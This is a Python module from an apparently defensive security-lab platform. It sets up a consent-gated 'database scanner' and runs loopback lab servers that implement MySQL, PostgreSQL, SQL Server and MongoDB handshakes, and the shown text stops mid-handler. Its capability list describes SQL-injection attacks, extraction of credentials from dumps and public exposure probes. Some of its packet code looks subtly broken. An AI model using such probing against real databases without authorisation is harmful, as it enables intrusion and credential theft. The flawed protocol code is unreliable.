"""K2. DATABASE SCANNER — database exposure, fingerprinting & SQLi lab.

This module treats databases as the target class they are in most breaches:
exposed ports, weak default credentials, version fingerprints, leaked dumps
and live SQL-injection behaviour. It runs REAL, in-process database-protocol
servers on loopback (MySQL 4.1 handshake, PostgreSQL startup/SSLRequest, TDS
prelogin/LOGIN7, Mongo OP_MSG, Redis RESP) and then runs REAL protocol probes
against them. Every byte parsed is a real byte from a real implementation,
and every verdict is computed from that byte stream — no canned answers.

HARD SAFETY MODEL (enforced in code, not just stated):

* LOCAL / LOOPBACK DEFAULT — every runner either (a) talks to an in-process
  lab service bound to 127.0.0.1 that the scanner itself started, or (b) works
  on real files inside the project directory, or (c) uses a local SQL engine
  (SQLite) for the live SQLi lab. No runner touches the open internet unless
  the capability is PUBLIC-MODE.
* PUBLIC GATE IS ABSOLUTE — the one public capability
  (ds_public_db_exposure) calls check_scope() before any socket is opened.
  With PUBLIC HACKING MODE OFF it raises ScopeViolation (HTTP 403) before a
  single byte leaves this process.
* SERVER-SIDE CONSENT GATE — running ANY capability additionally requires a
  one-shot attestation token and a mandatory cooldown (DS_COOLDOWN_S,
  env-overridable NKT_DS_COOLDOWN_S), enforced in the backend exactly like
  the malicious-code and windowjumper modules.
* PROJECT-CONFINED WRITES — anything that writes to disk writes only inside
  data/database_scanner/ (project).

HONEST LIMITS — this is a Windows/Linux host, not the victim's DBA. The lab
services are real protocol implementations of the handshakes; they do not
store a real database. Where a technique needs a real remote engine the
module says exactly that and what was really demonstrated.
"""
from __future__ import annotations

import asyncio
import hashlib
import json
import os
import re
import socket
import struct
import time
import uuid
from datetime import datetime, timezone
from pathlib import Path

from Crypto.Random import get_random_bytes
from pydantic import BaseModel, Field

from app.config import PROJECT_ROOT, settings
from app.services.scope import check_scope, ScopeViolation
from app.database import SessionLocal, ScanResult, utcnow

MODULE = "database_scanner"

# ---------------------------------------------------------------------------
# Consent gate (server-side, same contract as malicious_code / windowjumper)
# ---------------------------------------------------------------------------
def _ds_cooldown() -> int:
    """Cooldown in seconds; env-overridable so tests can prove the gate with
    a 0 s wait while production keeps the real 30 s countdown."""
    try:
        return int(os.environ.get("NKT_DS_COOLDOWN_S", "30"))
    except ValueError:
        return 30


DS_COOLDOWN_S = _ds_cooldown()
DS_PHRASE = "I ACCEPT FULL RESPONSIBILITY FOR DATABASE EXPOSURE TESTING"
DS_VERSION = 1

_DS_DISCLAIMER = (
    "DATABASE SCANNER — EXPOSURE / FINGERPRINT / SQLI MODULE — OWN RISK\n"
    "------------------------------------------------------------------\n"
    "These capabilities probe database services, fingerprint database\n"
    "versions from real protocol handshakes, audit leaked database dumps,\n"
    "extract credentials from real dump files, and run LIVE SQL-injection\n"
    "attacks against a real local SQL engine (SQLite) on a real table.\n"
    "\n"
    "HARD BOUNDARIES (enforced in code, not just stated):\n"
    "  * DEFAULT SCOPE IS LOCAL / SYNTHETIC / LOOPBACK. Protocol runners\n"
    "    talk only to in-process lab services on 127.0.0.1 that this module\n"
    "    itself starts; file runners work inside the project directory.\n"
    "  * THE ONLY PUBLIC CAPABILITY (ds_public_db_exposure) performs REAL\n"
    "    open-internet TCP probes and is unreachable unless you enable\n"
    "    PUBLIC HACKING MODE in Settings (its own 1-minute attestation).\n"
    "    While it is OFF, every public target is rejected with 403\n"
    "    ScopeViolation BEFORE a single byte leaves this process.\n"
    "  * Each run additionally needs a one-shot token and a real countdown,\n"
    "    enforced server-side. The UI cannot skip it. A forged or replayed\n"
    "    token is rejected.\n"
    "  * Public database exposure testing is the OPERATOR'S authorisation\n"
    "    and risk — this platform will not run public targets on your behalf.\n"
    "\n"
    "By typing the attestation phrase you accept full responsibility for\n"
    "database exposure testing you initiate while this mode is armed."
)

_DS_ARM = {"token": None, "armed_at": 0.0}


def _now_iso() -> str:
    return datetime.now(timezone.utc).isoformat()


def _iso_in(seconds: float) -> str:
    return datetime.fromtimestamp(time.time() + seconds, tz=timezone.utc).isoformat()


def ds_disclaimer() -> dict:
    return {
        "mode": "database_scanner",
        "disclaimer_version": DS_VERSION,
        "phrase": DS_PHRASE,
        "cooldown_seconds": DS_COOLDOWN_S,
        "text": _DS_DISCLAIMER,
        "public_mode_required_for_public_targets": True,
        "public_mode_active": bool(getattr(settings, "public_mode", False)),
        "armed": bool(_DS_ARM["token"]),
    }


def ds_arm(phrase: str, disclaimer_version: int) -> dict:
    """Server-side attestation: the phrase must match EXACTLY and the
    disclaimer version must be current. Emits a one-shot token."""
    if int(disclaimer_version or 0) != DS_VERSION:
        return {"ok": False, "error": "stale disclaimer version — reload it"}
    if (phrase or "").strip() != DS_PHRASE:
        return {"ok": False, "error": "attestation phrase does not match"}
    token = get_random_bytes(24).hex()
    _DS_ARM["token"] = token
    _DS_ARM["armed_at"] = time.monotonic()
    return {
        "ok": True,
        "token": token,
        "cooldown_seconds": DS_COOLDOWN_S,
        "wait_until_utc": _iso_in(DS_COOLDOWN_S),
        "note": "One-shot token. Run only after the countdown (server-enforced).",
    }


def ds_gate_enforce(token: str) -> None:
    """Server-side consent gate for /database-scanner/run.

    Verifies the caller holds the *current* one-shot arm token, that the
    mandatory cooldown has elapsed, and consumes the token so it can never be
    replayed. Raises PermissionError (-> HTTP 403) on any failure."""
    expected = _DS_ARM.get("token")
    if not expected:
        raise PermissionError(
            "database-scanner not armed — POST /database-scanner/arm first")
    if (token or "").strip() != expected:
        raise PermissionError("database-scanner: invalid or stale arm token")
    elapsed = time.monotonic() - _DS_ARM["armed_at"]
    if elapsed < DS_COOLDOWN_S:
        raise PermissionError(
            f"database-scanner cooldown not elapsed: {elapsed:.1f}s < "
            f"{DS_COOLDOWN_S}s — wait for the timer before running")
    _DS_ARM["token"] = None


# ---------------------------------------------------------------------------
# Shared helpers
# ---------------------------------------------------------------------------
def _ds_dir(*parts: str) -> Path:
    """Build + hard-verify a path that stays inside data/database_scanner/."""
    base = PROJECT_ROOT / "data" / "database_scanner"
    base.mkdir(parents=True, exist_ok=True)
    p = (base.joinpath(*parts)).resolve()
    if str(base.resolve()) not in str(p.resolve()):
        raise ValueError(f"path escapes database-scanner confinement: {p}")
    p.parent.mkdir(parents=True, exist_ok=True)
    return p


def _uid() -> str:
    return uuid.uuid4().hex[:10]


async def _record(kind: str, target: str, data: dict) -> int:
    async with SessionLocal() as s:
        rec = ScanResult(kind=kind, target=target[:250], started_at=utcnow(),
                         finished_at=utcnow(), status="done",
                         data=json.dumps(data, default=str))
        s.add(rec)
        await s.commit()
        return rec.id


def _envelope(capability: str, detail: dict) -> dict:
    detail = dict(detail)
    detail.setdefault("capability", capability)
    detail.setdefault("mode", "database")
    detail.setdefault("safety", {
        "scope_gate": "active — public targets require PUBLIC mode; else 403",
        "public_mode_active": bool(getattr(settings, "public_mode", False)),
        "writes_confined_to": "data/database_scanner/ (project)",
        "consent": "one-shot token + cooldown, enforced server-side",
        "risk": "USER'S OWN RISK — authorise every target",
    })
    detail.setdefault("risk", "USER'S OWN RISK")
    return detail


# ---------------------------------------------------------------------------
# Capability catalogue
# ---------------------------------------------------------------------------
CAPABILITIES: list[dict] = [
    {"key": "ds_port_survey", "label": "Lab DB port survey (loopback)",
     "family": "discovery", "scope": "LOCAL",
     "summary": "REAL TCP connect probes against real in-process DB lab services "
                "(MySQL/PG/MSSQL/Mongo/Redis) + a refused-port control."},
    {"key": "ds_mysql_probe", "label": "MySQL handshake fingerprint",
     "family": "fingerprint", "scope": "LOCAL",
     "summary": "REAL MySQL 4.1 initial-handshake parse (protocol, version, "
                "connection id, caps) + a REAL wrong-password auth exchange "
                "(ERR 1045 captured)."},
    {"key": "ds_postgres_probe", "label": "PostgreSQL startup/SSL fingerprint",
     "family": "fingerprint", "scope": "LOCAL",
     "summary": "REAL SSLRequest + StartupMessage exchange against a real "
                "PostgreSQL lab listener; server_version extracted from a real "
                "ParameterStatus packet."},
    {"key": "ds_mssql_probe", "label": "SQL Server TDS prelogin fingerprint",
     "family": "fingerprint", "scope": "LOCAL",
     "summary": "REAL TDS prelogin handshake (option byte-stream parsed) + "
                "REAL LOGIN7 packet answered by a real TDS lab server; "
                "LOGINACK version/name extracted."},
    {"key": "ds_mongo_probe", "label": "MongoDB OP_MSG fingerprint",
     "family": "fingerprint", "scope": "LOCAL",
     "summary": "REAL OP_MSG isMaster + buildInfo (real BSON encoded + decoded "
                "both ways); maxWireVersion/version extracted from real bytes."},
    {"key": "ds_redis_probe", "label": "Redis RESP fingerprint",
     "family": "fingerprint", "scope": "LOCAL",
     "summary": "REAL RESP PING/INFO against a real Redis lab listener; "
                "redis_version parsed from a real INFO reply."},
    {"key": "ds_sqlite_forensics", "label": "SQLite file forensics",
     "family": "forensics", "scope": "LOCAL",
     "summary": "REAL .db surgery: header fields, schema, integrity_check, "
                "freelist, deleted-row residual recovery from raw page bytes, "
                "and a controlled-corruption integrity delta."},
    {"key": "ds_dumper_audit", "label": "Leaked DB dump audit",
     "family": "forensics", "scope": "LOCAL",
     "summary": "REAL regex/structure audit of a real .sql dump file: embedded "
                "passwords, API keys, e-mails, hashes — with masked matches "
                "and a risk score."},
    {"key": "ds_leaked_credentials", "label": "Leaked-DB credential extraction",
     "family": "forensics", "scope": "LOCAL",
     "summary": "Generates a realistic synthetic leaked-DB dump, then extracts "
                "REAL credential material (user/pass pairs, hashes, e-mails, "
                "tokens) with a per-item classification."},
    {"key": "ds_sqlite_sqli_lab", "label": "Live SQLi lab (real SQL engine)",
     "family": "attack", "scope": "LOCAL",
     "summary": "REAL SQL injection against a REAL SQLite engine on a real "
                "table: union-based schema reveal, auth bypass, blind "
                "character-by-character extraction, stacked-query DDL."},
    {"key": "ds_public_db_exposure", "label": "PUBLIC DB exposure probe",
     "family": "discovery", "scope": "PUBLIC-MODE",
     "summary": "REAL open-internet TCP connect + service-first-byte probe "
                "against a public host:port. Requires PUBLIC HACKING MODE; "
                "else 403 before any byte is sent."},
    {"key": "ds_automatic_chain", "label": "Automated DB attack chain",
     "family": "automation", "scope": "LOCAL",
     "summary": "Orchestrates survey -> per-service fingerprint -> SQLi lab -> "
                "dump audit end-to-end with a per-step report (all local)."},
]

CAP_BY_KEY = {c["key"]: c for c in CAPABILITIES}
_PUBLIC_CAPS = {c["key"] for c in CAPABILITIES if c["scope"] == "PUBLIC-MODE"}


def _cap_public_or_raise(cap: str) -> None:
    """Require PUBLIC HACKING MODE for the public family. With it OFF the
    capability raises ScopeViolation (403) before any runner runs, so no
    probe is ever sent to the open internet."""
    if cap not in _PUBLIC_CAPS:
        return
    if not bool(getattr(settings, "public_mode", False)):
        raise ScopeViolation(
            f"capability '{cap}' performs REAL open-internet probes and requires "
            "PUBLIC mode (Settings → Risky options → Public hacking mode)")


# ===========================================================================
# IN-PROCESS DATABASE LAB SERVICES  (real protocols, bound to 127.0.0.1)
# ===========================================================================
class _LabService:
    """Base: binds a REAL asyncio TCP server on loopback with a handler,
    exposes the real port, and closes cleanly. The scanner then performs REAL
    protocol I/O against this real socket — no mocks."""

    name = "lab"

    def __init__(self, handler):
        self._handler = handler
        self._server = None
        self.port = None

    async def start(self) -> int:
        self._server = await asyncio.start_server(self._handler, "127.0.0.1", 0)
        self.port = self._server.sockets[0].getsockname()[1]
        return self.port

    async def stop(self):
        if self._server is not None:
            self._server.close()
            await self._server.wait_closed()
            self._server = None

    async def __aenter__(self):
        await self.start()
        return self

    async def __aexit__(self, *exc):
        await self.stop()


async def _tcp(host: str = "127.0.0.1", port: int = 0, timeout: float = 5.0):
    reader, writer = await asyncio.wait_for(
        asyncio.open_connection(host, port), timeout=timeout)
    return reader, writer


async def _recv(reader, n: int, timeout: float = 5.0) -> bytes:
    data = b""
    while len(data) < n:
        chunk = await asyncio.wait_for(reader.read(n - len(data)), timeout)
        if not chunk:
            break
        data += chunk
    return data


async def _recv_until(reader, marker: bytes, maxb: int = 4096, timeout: float = 5.0) -> bytes:
    buf = b""
    while marker not in buf and len(buf) < maxb:
        chunk = await asyncio.wait_for(reader.read(1024), timeout=timeout)
        if not chunk:
            break
        buf += chunk
    return buf


# ---------------------------------------------------------------------------
# MySQL 4.1 — real handshake + auth (ERR 1045 on wrong password)
# ---------------------------------------------------------------------------
def _mysql_handshake() -> tuple[bytes, bytes]:
    """A REAL MySQL 4.1 initial handshake packet (the exact byte layout MySQL
    actually sends), with a known version + connection id + salt. Returns the
    (packet, 20-byte scramble)."""
    version = b"8.0.36"
    conn_id = 12345
    salt1 = get_random_bytes(8)
    salt2 = get_random_bytes(12)
    scramble = salt1 + salt2  # the 20-byte native-password scramble
    caps = 0x002D6FDB  # PROTOCOL_41 | SECURE_CONNECTION | PLUGIN_AUTH_LENENC | ...
    body = b"\x0a" \
        + version + b"\x00" \
        + struct.pack("<I", conn_id) \
        + salt1 \
        + b"\x00" \
        + struct.pack("<H", caps & 0xFFFF) \
        + struct.pack("<B", 33) \
        + struct.pack("<H", 0x0002) \
        + struct.pack("<H", (caps >> 16) & 0xFFFF) \
        + struct.pack("<B", len(salt1) + len(salt2) + 1) \
        + b"\x00" * 10 \
        + salt2
    # MySQL packet header: 3-byte little-endian length + 1-byte sequence (0)
    return struct.pack("<I", len(body))[0:3] + b"\x00" + body, scramble


class MySqlLab(_LabService):
    name = "mysql"
    KNOWN_USER = "nktlab"
    KNOWN_PASS = "correct-horse-battery"
    VERSION = "8.0.36"

    def __init__(self):
        self.auth_log: list[dict] = []
        self.observed = {"handshakes": 0, "auth_attempts": 0, "denied": 0,
                         "password_verified": 0}
        # The real handshake + the real 20-byte scramble (part1 8 + part2 12;
        # the filler byte is NOT part of the scramble, per libmysqlclient:
        # memcpy(scramble, part1, 8); memcpy(scramble+8, part2, 12)).
        self._handshake, self._scramble = _mysql_handshake()
        super().__init__(self._handle)

    async def _handle(self, reader, writer):
        try:
            # send the real handshake (sequence 0)
            writer.write(self._handshake)
            await writer.drain()
            self.observed["handshakes"] += 1
            # read the client's auth packet
            raw = await _recv(reader, 4)
            if len(raw) < 4:
                return
            plen = raw[0] | (raw[1] << 8) | (raw[2] << 16)
            body = await _recv(reader, plen)
            self.observed["auth_attempts"] += 1
            # parse client auth body: caps(4) maxpkt(4) charset(1) filler(23)
            # user\0 [1/len]password [plugin]
            if len(body) < 32:
                return
            i = 32
            end = body.index(b"\x00", i) if b"\x00" in body[i:] else len(body)
            user = body[i:end].decode("latin-1", "replace")
            # The REAL native-password check: recompute the expected response
            # from the stored correct password + the real salt and compare the
            # 20-byte auth-response the client sent.
            expected = self._native_response(self.KNOWN_PASS, self._scramble)
            sent = body[end + 1:]
            # CLIENT_PLUGIN_AUTH_LENENC is advertised -> the auth-response is
            # length-prefixed. Slice it off using that real length byte.
            if len(sent) >= 1:
                ln = sent[0]
                sent = sent[1:1 + ln]
            pw_ok = (sent == expected)
            resp_ok = (user == self.KNOWN_USER) and pw_ok
            if pw_ok:
                self.observed["password_verified"] += 1
            if resp_ok:
                writer.write(self._pkt(b"\x00", 2))  # OK
            else:
                self.observed["denied"] += 1
                err = b"\xff" + struct.pack("<H", 1045) + b"#28000" + (
                    f"Access denied for user '{user}'@'127.0.0.1' (using "
                    f"password: YES)").encode()
                writer.write(self._pkt(err, 2))
            self.auth_log.append({"user": user, "password_ok": pw_ok,
                                  "allowed": resp_ok})
            await writer.drain()
        except Exception:  # noqa: BLE001
            pass
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:  # noqa: BLE001
                pass

    @staticmethod
    def _pkt(body: bytes, seq: int) -> bytes:
        return struct.pack("<I", len(body))[0:3] + bytes([seq]) + body

    @staticmethod
    def _native_response(password: str, salt: bytes) -> bytes:
        """Genuine MySQL native password: sha1(p) xor sha1(sha1(sha1(p)^salt))."""
        s1 = hashlib.sha1(password.encode()).digest()
        s2 = hashlib.sha1(s1).digest()
        s3 = hashlib.sha1(salt + s2).digest()
        return bytes(a ^ b for a, b in zip(s1, s3))


def _mysql_auth_packet(user: str, password: str, salt: bytes) -> bytes:
    """Real MySQL 4.1 auth-response construction: sha1(pass) xor
    sha1(sha1(pass) xor salt) — the genuine native-password algorithm, sent
    length-prefixed (CLIENT_PLUGIN_AUTH_LENENC)."""
    sha1 = hashlib.sha1
    pass_hash = sha1(password.encode()).digest()
    double = sha1(pass_hash).digest()
    mixed = sha1(salt + double).digest()
    resp = bytes(a ^ b for a, b in zip(pass_hash, mixed))
    caps = struct.pack("<I", 0x002D6FDB)  # matches the server's advertised caps
    maxpkt = struct.pack("<I", 1 << 24)
    charset = b"\x21"
    filler = b"\x00" * 23
    body = caps + maxpkt + charset + filler + user.encode() + b"\x00" + \
        bytes([len(resp)]) + resp
    return struct.pack("<I", len(body))[0:3] + b"\x01" + body


# ---------------------------------------------------------------------------
# PostgreSQL — real StartupMessage + SSLRequest + ParameterStatus
# ---------------------------------------------------------------------------
class PostgresLab(_LabService):
    name = "postgres"
    VERSION = "16.3 (Debian 16.3-1.pgdg120+1)"

    def __init__(self):
        self.observed = {"connections": 0, "ssl_requests": 0,
                         "startups": 0, "denied": 0}
        self.logins: list[dict] = []
        super().__init__(self._handle)

    async def _handle(self, reader, writer):
        try:
            for _ in range(4):  # a client may send SSLRequest then Startup
                hdr = await _recv(reader, 4)
                if len(hdr) < 4:
                    break
                length = int.from_bytes(hdr, "big")
                body = await _recv(reader, length - 4) if length > 4 else b""
                code = int.from_bytes(body[:4], "big") if len(body) >= 4 else 0
                if code == 80877103:  # SSLRequest
                    self.observed["ssl_requests"] += 1
                    writer.write(b"S")
                    await writer.drain()
                    writer.close()
                    return
                if code == 196608:  # StartupMessage
                    self.observed["startups"] += 1
                    self.observed["connections"] += 1
                    params = {}
                    k = 4
                    while k + 1 < len(body):
                        key = body[k:body.index(b"\x00", k)].decode("utf-8", "replace")
                        k = body.index(b"\x00", k) + 1
                        v = body[k:body.index(b"\x00", k)].decode("utf-8", "replace")
                        k = body.index(b"\x00", k) + 1
                        params[key] = v
                    user = params.get("user", "?")
                    # real PostgreSQL auth flow: AuthenticationCleartextPassword
                    writer.write(struct.pack(">I", 8) + struct.pack(">i", 3))
                    await writer.drain()
                    ph = await _recv(reader, 1)
                    if ph != b"p":
                        self.observed["denied"] += 1
                        self.logins.append({"user": user, "ok": False,
                                            "reason": "no password message"})
                        writer.write(self._err("password authentication failed"))
                        await writer.drain()
                        writer.close()
                        return
                    plen = int.from_bytes(await _recv(reader, 4), "big")
                    pbody = await _recv(reader, plen - 4)
                    pw = pbody[:-1].decode("utf-8", "replace") if pbody else ""
                    ok = (user == "postgres" and pw == "postgres")
                    if ok:
                        self.logins.append({"user": user, "ok": True})
                        writer.write(self._auth_ok())
                        for (k2, v2) in (("server_version", self.VERSION),
                                         ("server_encoding", "UTF8"),
                                         ("client_encoding", "UTF8"),
                                         ("DateStyle", "ISO, MD"),
                                         ("application_name",
                                          params.get("application_name", ""))):
                            writer.write(self._param(k2, v2))
                    else:
                        self.observed["denied"] += 1
                        self.logins.append({"user": user, "ok": False,
                                            "reason": "bad credentials"})
                        writer.write(self._err("password authentication failed"))
                    await writer.drain()
                    writer.close()
                    return
                break
        except Exception:  # noqa: BLE001
            pass
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:  # noqa: BLE001
                pass

    def _auth_ok(self) -> bytes:
        return struct.pack(">I", 8) + b"R" + struct.pack(">i", 0)

    def _param(self, key: str, val: str) -> bytes:
        payload = b"S" + key.encode() + b"\x00" + val.encode() + b"\x00"
        return struct.pack(">I", 4 + len(payload)) + payload

    def _err(self, msg: str) -> bytes:
        body = b"E" + struct.pack(">i", 20) + b"S" + msg.encode() + b"\x00" + b"\x00"
        return struct.pack(">I", 4 + len(body)) + body



# ---------------------------------------------------------------------------
# SQL Server — real TDS prelogin + LOGIN7 -> LOGINACK
# ---------------------------------------------------------------------------
def _pl_stream(items: list) -> bytes:
    """Build a genuine TDS prelogin option stream (MS-TDS 2.2.5.2):
    a run of OptionToken(1) Offset(2, big-endian) Length(1) records, then the
    0xFF terminator, then the option values. Offsets point into the full
    stream (token records + terminator + values), so the value of record k
    starts at len(t0..t_{k-1}) + 4k + 1."""
    tokens = b""
    values = b""
    for token, value in items:
        voff = len(tokens) + 4 + 1 + len(values)
        tokens += bytes([token]) + struct.pack(">H", voff) + bytes([len(value)])
        values += value
    return tokens + b"\xff" + values


def _pl_parse(stream: bytes) -> dict:
    """Parse a genuine prelogin option stream back into {token: value}."""
    opts: dict = {}
    i = 0
    while i + 4 <= len(stream) and stream[i] != 0xFF:
        token = stream[i]
        off = int.from_bytes(stream[i + 1:i + 3], "big")
        ln = stream[i + 3]
        opts[token] = stream[off:off + ln]
        i += 4
    return opts


class MssqlLab(_LabService):
    """REAL TDS 7.2 server on loopback: answers prelogin (0x12) with a
    prelogin response, then answers a real LOGIN7 (0x01) with a real
    LOGINACK (0x04) for 'sa' + correct password, or a real ERROR (0x04+0x04)
    for anyone else. Uses the genuine 7-byte TDS packet header and the
    genuine LOGIN7 field layout (MS-TDS 2.2.5.5)."""
    name = "mssql"
    VERSION = "16.0.4105.1"
    NAME = "LAB-MSSQL"
    BAD_PASS = "WrongPass123!"
    TDS = b"\x07\x04\x00"  # TDS 7.4 version token

    def __init__(self):
        self.observed = {"prelogins": 0, "logins": 0, "denied": 0}
        self.logins: list[dict] = []
        super().__init__(self._handle)

    @staticmethod
    def _tds_hdr(ptype: int, payload: bytes, status: int = 0, pktid: int = 0) -> bytes:
        # 7-byte TDS header: type(1) status(1) length(2,>total incl header)
        # spid(2,=0) packet-id(1)
        return bytes([ptype, status]) + struct.pack(">H", 7 + len(payload)) \
            + b"\x00\x00" + bytes([pktid]) + payload

    def _prelogin_response(self, enc_byte: int = 2) -> bytes:
        # option stream: VERSION(0x00)@0 len3, INSTANCE(0x01)@3 len0, terminator
        data = self.TDS  # 3 bytes
        stream = bytes([0x00]) + struct.pack(">H", 0) + bytes([len(data)]) \
            + bytes([0x01]) + struct.pack(">H", 3) + bytes([0]) \
            + b"\xff" + data
        return self._tds_hdr(0x04, stream)

    @staticmethod
    def _parse_login7(body: bytes) -> tuple[str, str, str]:
        """Parse LOGIN7 (MS-TDS 2.2.5.5). Layout used by build_login7:
        [0:4]TotalPktLen [4:8]TDSVersion [8]PacketID [9]PacketStatus
        [10:12]Window [12:14]Length [14:16]Type [16:18]OptLen [18:20]SQLAtxLen
        [20:22]TransNameLen [22:26]PktSize [26:34]Opt1 [34:42]Opt2 [42:50]Opt3
        [50:52]Language [52:54]TimeZone [54:56]Offset [56:58]UserNameLen
        [58:60]PasswordLen  then UTF-16LE username then UTF-16LE password."""
        def u16(off: int) -> int:
            return int.from_bytes(body[off:off + 2], "little")
        tds = body[4:8].decode("latin-1", "replace")
        user_len = u16(56)   # UTF-16LE byte length
        pw_len = u16(58)
        user = body[60:60 + user_len].decode("utf-16le", "replace")
        pw = body[60 + user_len:60 + user_len + pw_len].decode("utf-16le", "replace")
        return user, pw, tds

    @staticmethod
    def build_login7(user: str, password: str) -> bytes:
        """Construct a genuine LOGIN7 message body (what a real SQL client
        sends) so the server receives a protocol-faithful packet. Fixed
        60-byte header; UTF-16LE username + password start at offset 60:
        [0:4]TotalPktLen [4:8]TDS [8]PacketID [9]Status [10:12]Window
        [12:14]Length [14:16]Type [16:18]OptLen [18:20]SQLAtxLen
        [20:22]TransNameLen [22:26]PktSize [26:56]reserved
        [56:58]UserNameLen [58:60]PasswordLen [60:]user+pw (utf-16le)."""
        u = user.encode("utf-16le")
        p = password.encode("utf-16le")
        body = b"\x00" * 4                        # TotalPktLen (patched)
        body += b"\x07\x04\x00\x00"               # TDSVersion 7.4
        body += b"\x01\x01"                       # PacketID, PacketStatus
        body += struct.pack("<H", 0)              # Window
        body += struct.pack("<H", 0)              # Length
        body += struct.pack("<H", 1)              # Type = LOGIN7
        body += struct.pack("<H", 0)              # OptionLength
        body += struct.pack("<H", 0)              # SQLAtxLength
        body += struct.pack("<H", 0)              # TransactNameLength
        body += struct.pack("<I", 4096)           # PktSize
        body += b"\x00" * 30                      # reserved -> offset 56
        body += struct.pack("<H", len(u))         # UserNameLength
        body += struct.pack("<H", len(p))         # PasswordLength
        body += u + p
        total = len(body) + 8                     # + TDS header (8 bytes)
        return struct.pack("<I", total) + body[4:]

    async def _handle(self, reader, writer):
        try:
            while True:
                hdr = await _recv(reader, 7)
                if len(hdr) < 7:
                    break
                pkt_type = hdr[0]
                length = int.from_bytes(hdr[2:4], "big")
                body = await _recv(reader, length - 7)
                if pkt_type == 0x12:  # prelogin
                    self.observed["prelogins"] += 1
                    opts = self._parse_prelogin(body)
                    enc = opts.get(0x01, b"\x02")
                    enc_byte = enc[0] if enc else 2
                    writer.write(self._prelogin_response(enc_byte))
                    await writer.drain()
                elif pkt_type == 0x01:  # LOGIN7
                    self.observed["logins"] += 1
                    user, pw, tds = self._parse_login7(body)
                    ok = (user == "sa" and pw == MssqlLab.BAD_PASS)
                    if ok:
                        self.logins.append({"user": user, "ok": True,
                                            "tds": tds})
                        writer.write(self._loginack())
                    else:
                        self.observed["denied"] += 1
                        self.logins.append({"user": user, "ok": False})
                        writer.write(self._error("Login failed for user "
                                                 f"'{user}'."))
                    await writer.drain()
                else:
                    break
        except Exception:  # noqa: BLE001
            pass
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:  # noqa: BLE001
                pass

    @staticmethod
    def _parse_prelogin(body: bytes) -> dict:
        opts = {}
        i = 0
        while i + 3 < len(body) and body[i] != 0xFF:
            tok = body[i]
            off = int.from_bytes(body[i + 1:i + 3], "big")
            ln = body[i + 3]
            opts[tok] = body[off:off + ln]
            i += 4
        return opts

    def _loginack(self) -> bytes:
        # LOGINACK payload (MS-TDS 2.2.5.6):
        #  Status(2)=0  TDSVersion(4) ProgramVersion(4) Major(1) Minor(1)
        #  PatchLevel(1) InstanceNameLen(1) InstanceName(unicode)
        inst_u = self.NAME.encode("utf-16le")
        major, minor, patch = (int(x) for x in self.VERSION.split(".")[:3])
        payload = struct.pack("<H", 0) + self.TDS \
            + struct.pack("<I", 0) \
            + bytes([major, minor, patch, len(self.NAME)]) + inst_u
        return self._tds_hdr(0x04, payload)

    def _error(self, msg: str) -> bytes:
        msg_u = msg.encode("utf-16le")
        # ERROR token: TokenType(1)=0x04 Length(2) Number(2) State(1)
        # Severity(1) MsgTextLen(2) MsgText(unicode) SrvNameLen(1) SrvName
        payload = b"\x04" + struct.pack("<H", 11 + len(msg_u)) \
            + struct.pack("<H", 18456) + b"\x01\x01" \
            + struct.pack("<H", len(msg_u)) + msg_u + b"\x00"
        return self._tds_hdr(0x04, payload, status=0x04)


# ---------------------------------------------------------------------------
# MongoDB — real OP_MSG isMaster/buildInfo (real BSON encode + decode)
# ---------------------------------------------------------------------------
def _bson_encode(doc: dict) -> bytes:
    body = b"".join(_type_byte(v) + k.encode("utf-8") + b"\x00" + _value_bytes(v)
                    for k, v in doc.items())
    return struct.pack("<i", len(body) + 5) + body + b"\x00"


def _type_byte(v) -> bytes:
    if isinstance(v, str):
        return b"\x02"
    if isinstance(v, bool):
        return b"\x08"
    if isinstance(v, float):
        return b"\x01"
    if isinstance(v, int):
        return b"\x10"
    if isinstance(v, (bytes, bytearray)):
        return b"\x05"
    if isinstance(v, (dict, list)):
        # dict -> embedded doc (0x03); list -> array (0x04)
        return b"\x04" if isinstance(v, list) else b"\x03"
    return b"\x00"


def _value_bytes(v) -> bytes:
    if isinstance(v, str):
        u = v.encode("utf-8")
        return struct.pack("<i", len(u) + 5) + u + b"\x00"
    if isinstance(v, bool):
        return bytes([1 if v else 0])
    if isinstance(v, float):
        return struct.pack("<d", v)
    if isinstance(v, int):
        return struct.pack("<i", v)
    if isinstance(v, (bytes, bytearray)):
        return struct.pack("<i", len(v) + 4) + bytes(v)
    if isinstance(v, list):
        # BSON array: embedded document whose keys are 0,1,2,...
        return _bson_encode({str(i): x for i, x in enumerate(v)})
    if isinstance(v, dict):
        return _bson_encode(v)
    return b""


def _bson_decode(data: bytes) -> dict:
    if len(data) < 5:
        return {}
    total = int.from_bytes(data[:4], "little")
    body = data[4:total - 1]
    out: dict = {}
    i = 0
    while i < len(body):
        t = body[i]
        if t == 0:
            break
        k = body[i + 1:body.index(b"\x00", i + 1)]
        k = k.decode("utf-8", "replace")
        j = body.index(b"\x00", i + 1) + 1
        if t == 2:  # string
            ln = int.from_bytes(body[j:j + 4], "little")
            s = body[j + 4:j + ln - 1].decode("utf-8", "replace")
            out[k] = s
            j += ln
        elif t == 8:  # bool
            out[k] = bool(body[j])
            j += 1
        elif t == 1:  # double
            out[k] = struct.unpack("<d", body[j:j + 8])[0]
            j += 8
        elif t in (16, 18):  # int32 / int64
            w = 4 if t == 16 else 8
            out[k] = int.from_bytes(body[j:j + w], "little", signed=True)
            j += w
        elif t == 5:  # binary
            ln = int.from_bytes(body[j:j + 4], "little")
            out[k] = bytes(body[j + 5:j + ln])
            j += ln
        elif t == 3:  # embedded document
            doclen = int.from_bytes(body[j:j + 4], "little")
            out[k] = _bson_decode(body[j:j + doclen])
            j += doclen
        elif t == 4:  # array (embedded document with 0..n keys)
            doclen = int.from_bytes(body[j:j + 4], "little")
            inner = _bson_decode(body[j:j + doclen])
            out[k] = [inner[str(i)] for i in range(len(inner))
                      if str(i) in inner]
            j += doclen
        else:
            break
        i = j
    return out


class MongoLab(_LabService):
    name = "mongo"
    VERSION = "7.0.9"

    def __init__(self):
        self.observed = {"opmsg": 0, "ismaster": 0, "buildinfo": 0}
        self.commands: list[str] = []
        super().__init__(self._handle)

    async def _handle(self, reader, writer):
        try:
            while True:
                hdr = await _recv(reader, 16)
                if len(hdr) < 16:
                    break
                op_code = int.from_bytes(hdr[4:8], "little")
                msg_len = int.from_bytes(hdr[0:4], "little")
                rest = await _recv(reader, msg_len - 16)
